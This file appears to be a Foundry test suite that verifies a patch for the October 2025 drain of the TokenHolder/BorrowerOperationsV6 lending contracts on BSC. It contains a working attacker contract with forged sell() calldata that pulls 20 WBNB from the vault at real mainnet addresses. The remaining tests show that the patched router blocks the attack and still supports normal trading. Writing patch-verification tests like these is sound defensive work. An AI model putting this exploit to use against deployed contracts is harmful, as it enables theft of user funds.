// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the TokenHolder / BorrowerOperationsV6 drain (BSC, Oct 2025).
//
// The fix (patch/fix.diff): buy() and sell() of BorrowerOperationsV6 again require
// `whitelistedDexes[inchRouter]` before `inchRouter.call(...)`, the line Lavarage re-enabled in its
// redeployed implementation. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/...) compiled with the on-chain contract's exact compiler settings; it is built
// by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. It is etched over the implementation behind the BorrowerOperations proxy.
//
// Run: _shared/run_poc.sh 2025-10-TokenHolder_exp --match-path test/TokenHolder_patch.sol -vv

interface IWBNB {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

struct THCollateral {
    address collateralAddress;
    uint256 maxLendPerToken;
    uint256 interestRate;
    bool active;
    uint256 minAmount;
    uint256 maxExposure;
    uint256 currentExposure;
}

struct THLoan {
    uint256 id;
    uint256 amount;
    THCollateral collateral;
    uint256 collateralAmount;
    uint256 timestamp;
    address borrower;
    uint256 userPaid;
}

interface IBorrowerOperations {
    function buy(
        bytes calldata buyingCode,
        address tokenCollateral,
        uint256 borrowAmount,
        address tokenHolder,
        address inchRouter,
        address integratorFeeAddress,
        address whitelistedDex
    ) external payable;
    function sell(
        uint256 loanId,
        bytes calldata sellingCode,
        address tokenHolder,
        address inchRouter,
        address integratorFeeAddress,
        address whitelistedDex
    ) external payable;
    function addWhitelistedDex(address dex) external;
    function openingFee() external view returns (uint256);
    function profitFee() external view returns (uint256);
    function isWhitelistedDex(address dex) external view returns (bool);
    function loanRecords(address, uint256) external view returns (uint256 id, address tokenHolder);
}

interface ITokenHolder {
    function addCollateral(address, uint256, uint256, uint256, uint256) external;
    function loans(uint256) external view returns (THLoan memory);
}

address constant BORROWER_OPERATIONS = 0x616B36265759517AF14300Ba1dD20762241a3828; // proxy
address constant BORROWER_OPERATIONS_IMPL = 0x8c7f34436C0037742AeCf047e06fD4B27Ad01117; // vulnerable logic
address constant TOKEN_HOLDER_VAULT = 0x2EeD3DC9c5134C056825b12388Ee9Be04E522173; // proxy
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant ADMIN = 0x8432CD30C4d72Ee793399E274C482223DCA2bF9e; // BO admin, vault DEFAULT_ADMIN, FEE_ADDRESS

/// The DeFiHackLabs attack from test/TokenHolder_exp.sol, moved into its own contract so it can run
/// against both versions: same forged calldata, same sell() call, same fake TokenHolder callbacks.
contract TokenHolderAttacker {
    function run() external {
        uint256 loanId = 0;
        bytes memory sellingCode = abi.encodeWithSignature("privilegedLoan(address,uint256)", WBNB, 20 ether);
        address tokenHolder = address(this);
        address inchRouter = TOKEN_HOLDER_VAULT;
        address integratorFeeAddress = address(this);
        address whitelistedDex = address(this);
        IBorrowerOperations(BORROWER_OPERATIONS).sell(
            loanId, sellingCode, tokenHolder, inchRouter, integratorFeeAddress, whitelistedDex
        );
    }

    function loans(uint256) external view returns (THLoan memory) {
        THCollateral memory c = THCollateral(WBNB, 0, 0, false, 0, 0, 0);
        return THLoan(0, 0, c, 0, 0, address(this), 0);
    }

    function repayLoan(uint256, bool) external {}

    function privilegedLoan(address, uint256) external {}
}

/// Minimal 18-decimal token used as leveraged-position collateral in the functionality test.
contract MockCollateral {
    string public constant name = "Mock Collateral";
    string public constant symbol = "MCOL";
    uint8 public constant decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// A whitelisted swap router: buys collateral 1:1 for WBNB and sells it back 10% higher.
contract MockDex {
    MockCollateral public immutable col;

    constructor(MockCollateral _col) {
        col = _col;
    }

    function swapWbnbForCol(uint256 wbnbIn) external {
        IWBNB(WBNB).transferFrom(msg.sender, address(this), wbnbIn);
        col.transfer(msg.sender, wbnbIn);
    }

    function swapColForWbnb(uint256 colIn) external {
        col.transferFrom(msg.sender, address(this), colIn);
        IWBNB(WBNB).transfer(msg.sender, colIn * 11 / 10);
    }
}

contract TokenHolderPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8c7f34436c0037742aecf047e06fd4b27ad01117.hex";
    IBorrowerOperations constant BO = IBorrowerOperations(BORROWER_OPERATIONS);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 63856735 - 1);
        vm.label(BORROWER_OPERATIONS, "BorrowerOperationsV6");
        vm.label(TOKEN_HOLDER_VAULT, "TokenHolderVault");
        vm.label(WBNB, "WBNB");
    }

    function _applyPatch() internal {
        vm.etch(BORROWER_OPERATIONS_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched router lets anyone drain the vault (same attack, same fork block).
    function test_vulnerable_exploitDrainsVault() public {
        uint256 vaultBefore = IWBNB(WBNB).balanceOf(TOKEN_HOLDER_VAULT);
        TokenHolderAttacker attacker = new TokenHolderAttacker();
        attacker.run();
        uint256 gained = IWBNB(WBNB).balanceOf(address(attacker));
        uint256 vaultLost = vaultBefore - IWBNB(WBNB).balanceOf(TOKEN_HOLDER_VAULT);
        emit log_named_decimal_uint("vulnerable: attacker WBNB", gained, 18);
        emit log_named_decimal_uint("vulnerable: vault lost WBNB", vaultLost, 18);
        assertEq(vaultLost, 20 ether, "vault drained of 20 WBNB");
        assertEq(gained, 19.2 ether, "attacker keeps 19.2 WBNB");
    }

    /// The patched router: the same attack reverts at the router whitelist; the vault keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertFalse(BO.isWhitelistedDex(TOKEN_HOLDER_VAULT), "the vault is not a whitelisted DEX");
        uint256 vaultBefore = IWBNB(WBNB).balanceOf(TOKEN_HOLDER_VAULT);
        TokenHolderAttacker attacker = new TokenHolderAttacker();

        vm.expectRevert(bytes("Router not whitelisted"));
        attacker.run();

        emit log_named_decimal_uint("patched: vault WBNB before", vaultBefore, 18);
        emit log_named_decimal_uint("patched: vault WBNB after", IWBNB(WBNB).balanceOf(TOKEN_HOLDER_VAULT), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", IWBNB(WBNB).balanceOf(address(attacker)), 18);
        assertEq(IWBNB(WBNB).balanceOf(TOKEN_HOLDER_VAULT), vaultBefore, "vault keeps all its WBNB");
        assertEq(IWBNB(WBNB).balanceOf(address(attacker)), 0, "attacker gets nothing");
    }

    /// The patch keeps leverage trading working: with a whitelisted router a user opens a position with
    /// buy(), closes it with sell(), the vault is repaid in full and the user receives the profit.
    function test_patched_whitelistedRouterOpenAndClosePosition() public {
        _applyPatch();
        // The sparse fork state only holds the slots the original attack touched. Restore the three
        // facts the honest flow needs, with their real values at block 63,856,734 (read from a BSC
        // archive node): BorrowerOperations.admin (slot 3) = ADMIN, the vault's tokenHolded (slot 0)
        // = WBNB, and the vault's hasRole(DEFAULT_ADMIN_ROLE, ADMIN) = true (OZ v5 AccessControl
        // namespaced storage).
        vm.store(BORROWER_OPERATIONS, bytes32(uint256(3)), bytes32(uint256(uint160(ADMIN))));
        vm.store(TOKEN_HOLDER_VAULT, bytes32(uint256(0)), bytes32(uint256(uint160(WBNB))));
        bytes32 rolesBase = 0x02dd7bc7dec4dceedda775e58dd541e08a116c6c53815c0bd028192f7b626800;
        bytes32 adminRoleSlot = keccak256(abi.encode(ADMIN, keccak256(abi.encode(bytes32(0), rolesBase))));
        vm.store(TOKEN_HOLDER_VAULT, adminRoleSlot, bytes32(uint256(1)));

        MockCollateral col = new MockCollateral();
        MockDex dex = new MockDex(col);
        col.mint(address(dex), 10 ether);
        deal(WBNB, address(dex), 10 ether);

        vm.prank(ADMIN);
        BO.addWhitelistedDex(address(dex));
        vm.prank(ADMIN);
        ITokenHolder(TOKEN_HOLDER_VAULT).addCollateral(address(col), 0, 1 ether, 0, 10 ether);

        uint256 vaultBefore = IWBNB(WBNB).balanceOf(TOKEN_HOLDER_VAULT);
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);

        // Open: 1 BNB margin + 1 WBNB borrowed from the vault, swapped for 2 MCOL on the whitelisted dex.
        vm.prank(alice);
        BO.buy{value: 1 ether}(
            abi.encodeCall(MockDex.swapWbnbForCol, (2 ether)),
            address(col), 1 ether, TOKEN_HOLDER_VAULT, address(dex), address(0), address(dex)
        );
        (uint256 loanId, address holder) = BO.loanRecords(alice, 0);
        assertEq(holder, TOKEN_HOLDER_VAULT);
        THLoan memory loan = ITokenHolder(TOKEN_HOLDER_VAULT).loans(loanId);
        assertEq(loan.amount, 1 ether, "1 WBNB borrowed");
        assertEq(loan.borrower, alice);
        uint256 openingFee = BO.openingFee(); // 63 bps at the fork block
        uint256 colHeld = 2 ether - 2 ether * openingFee / 10000;
        assertEq(loan.collateralAmount, colHeld, "2 MCOL minus the opening fee, held by the vault");
        assertEq(col.balanceOf(TOKEN_HOLDER_VAULT), colHeld);
        assertEq(IWBNB(WBNB).balanceOf(TOKEN_HOLDER_VAULT), vaultBefore - 1 ether);

        // Close: the collateral is sold 10% higher, the vault is repaid, alice gets the rest.
        vm.prank(alice);
        BO.sell(
            loanId, abi.encodeCall(MockDex.swapColForWbnb, (colHeld)),
            TOKEN_HOLDER_VAULT, address(dex), address(0), address(dex)
        );

        uint256 afterRepay = colHeld * 11 / 10 - 1 ether; // sale proceeds minus the 1 WBNB repaid
        uint256 profit = afterRepay - 1 ether; // minus the 1 BNB margin (userPaid)
        uint256 fee = profit * BO.profitFee() / 10000 + 2 ether * openingFee / 10000;
        uint256 aliceOut = IWBNB(WBNB).balanceOf(alice);
        emit log_named_decimal_uint("patched: vault WBNB before open", vaultBefore, 18);
        emit log_named_decimal_uint("patched: vault WBNB after close", IWBNB(WBNB).balanceOf(TOKEN_HOLDER_VAULT), 18);
        emit log_named_decimal_uint("patched: alice WBNB after close", aliceOut, 18);
        assertEq(IWBNB(WBNB).balanceOf(TOKEN_HOLDER_VAULT), vaultBefore, "vault repaid in full");
        assertEq(col.balanceOf(TOKEN_HOLDER_VAULT), 0, "collateral released and sold");
        assertEq(ITokenHolder(TOKEN_HOLDER_VAULT).loans(loanId).amount, 0, "loan closed");
        assertEq(aliceOut, afterRepay - fee, "alice receives margin + profit - fees");
        assertGt(aliceOut, 1 ether, "alice ends with more than her 1 BNB margin");
    }
}
